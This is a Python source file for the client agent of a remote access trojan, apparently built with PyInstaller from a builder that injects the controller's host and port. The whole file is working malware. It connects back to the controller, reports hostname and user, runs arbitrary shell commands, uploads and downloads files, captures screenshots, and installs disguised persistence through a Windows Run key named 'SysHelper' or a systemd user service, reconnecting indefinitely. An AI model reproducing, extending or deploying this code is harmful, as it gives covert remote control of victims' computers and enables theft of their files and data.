import os
import socket
import subprocess
import sys
import time
import io

sys.path.insert(0, os.path.dirname(__file__))
from common import send_msg, recv_msg

# Конфиг инжектится билдером как переменные окружения в spec-файле PyInstaller.
HOST = os.environ.get("RAT_HOST", "127.0.0.1")
PORT = int(os.environ.get("RAT_PORT", "4444"))
RECONNECT_DELAY = 5
CHUNK = 64 * 1024


def _run_shell(cmd):
    try:
        out = subprocess.check_output(cmd, shell=True,
                                      stderr=subprocess.STDOUT, timeout=120)
        return out.decode(errors="replace")
    except subprocess.CalledProcessError as e:
        return e.output.decode(errors="replace")
    except Exception as e:
        return f"[err] {e}"


def _send_file(sock, path):
    if not os.path.isfile(path):
        send_msg(sock, {"type": "error", "msg": f"no such file: {path}"})
        return
    size = os.path.getsize(path)
    send_msg(sock, {"type": "file_begin", "name": os.path.basename(path), "size": size})
    with open(path, "rb") as f:
        while True:
            c = f.read(CHUNK)
            if not c:
                break
            sock.sendall(c)
    send_msg(sock, {"type": "file_end"})


def _recv_file(sock, path, size):
    path = os.path.abspath(path)
    os.makedirs(os.path.dirname(path) or ".", exist_ok=True)
    remaining = size
    with open(path, "wb") as f:
        while remaining > 0:
            c = sock.recv(min(CHUNK, remaining))
            if not c:
                raise ConnectionError("closed during upload")
            f.write(c)
            remaining -= len(c)
    send_msg(sock, {"type": "upload_done", "path": path, "size": size})


def _screenshot():
    try:
        from PIL import ImageGrab
        img = ImageGrab.grab()
        buf = io.BytesIO()
        img.save(buf, format="PNG")
        return buf.getvalue()
    except Exception:
        return None


def _persist():
    if os.name == "nt":
        import winreg
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                             r"Software\Microsoft\Windows\CurrentVersion\Run",
                             0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "SysHelper", 0, winreg.REG_SZ,
                          sys.executable)
        winreg.CloseKey(key)
        return "persisted (HKCU\\Run)"
    unit = os.path.expanduser("~/.config/systemd/user/rat.service")
    os.makedirs(os.path.dirname(unit), exist_ok=True)
    with open(unit, "w") as f:
        f.write("[Unit]\nDescription=sys\n[Service]\nExecStart="
                f"{sys.executable} {os.path.abspath(__file__)}\n"
                "Restart=always\n[Install]\nWantedBy=default.target\n")
    subprocess.run(["systemctl", "--user", "enable", "--now", "rat"], check=False)
    return f"persisted ({unit})"


def _handle(sock, msg, payload):
    t = msg.get("type")
    if t == "cmd":
        send_msg(sock, {"type": "cmd_out", "out": _run_shell(msg["cmd"])})
    elif t == "download":
        _send_file(sock, msg["path"])
    elif t == "upload":
        _recv_file(sock, msg["path"], msg["size"])
    elif t == "screenshot":
        data = _screenshot()
        if data is None:
            send_msg(sock, {"type": "error", "msg": "PIL not available"})
        else:
            send_msg(sock, {"type": "screenshot", "has_payload": True}, data)
    elif t == "persist":
        send_msg(sock, {"type": "info", "msg": _persist()})
    elif t == "kill":
        send_msg(sock, {"type": "info", "msg": "bye"})
        return False
    else:
        send_msg(sock, {"type": "error", "msg": f"unknown: {t}"})
    return True


def session():
    s = socket.create_connection((HOST, PORT), timeout=10)
    s.settimeout(None)
    send_msg(s, {"type": "hello", "os": os.name,
                 "host": socket.gethostname(),
                 "user": os.getenv("USERNAME") or os.getenv("USER")})
    alive = True
    while alive:
        m, p = recv_msg(s)
        alive = _handle(s, m, p)
    s.close()


def main():
    while True:
        try:
            session()
        except Exception as e:
            print(f"[agent] {e}; retry {RECONNECT_DELAY}s", file=sys.stderr)
            time.sleep(RECONNECT_DELAY)


if __name__ == "__main__":
    main()